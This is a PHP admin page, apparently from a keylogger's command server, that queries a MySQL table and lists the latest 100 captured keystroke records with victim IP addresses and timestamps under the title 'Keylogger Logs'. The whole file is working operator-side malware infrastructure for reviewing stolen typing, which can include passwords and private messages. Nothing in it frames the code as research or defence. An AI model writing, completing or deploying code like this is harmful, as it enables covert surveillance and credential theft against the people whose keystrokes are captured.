<?php
// admin/index.php
require_once __DIR__ . '/../config.php';

$conn = new mysqli($servername, $username, $password, $dbname);
$conn->set_charset("utf8mb4");

$result = $conn->query("SELECT * FROM logs ORDER BY received_at DESC LIMIT 100");
?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>Keylogger Logs</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
        table { width: 100%; border-collapse: collapse; margin-top: 20px; }
        th, td { padding: 10px; text-align: left; border-bottom: 1px solid #ddd; }
        th { background-color: #4CAF50; color: white; }
        tr:hover { background-color: #f1f1f1; }
        pre { white-space: pre-wrap; word-wrap: break-word; }
    </style>
</head>
<body>
    <h1>🔑 Últimos 100 registros</h1>
    <table>
        <thead>
            <tr>
                <th>ID</th>
                <th>IP</th>
                <th>Fecha</th>
                <th>Keystrokes</th>
            </tr>
        </thead>
        <tbody>
            <?php while ($row = $result->fetch_assoc()): ?>
            <tr>
                <td><?= htmlspecialchars($row['id']) ?></td>
                <td><?= htmlspecialchars($row['ip_address']) ?></td>
                <td><?= htmlspecialchars($row['received_at']) ?></td>
                <td><pre><?= htmlspecialchars($row['keystrokes']) ?></pre></td>
            </tr>
            <?php endwhile; ?>
        </tbody>
    </table>
</body>
</html>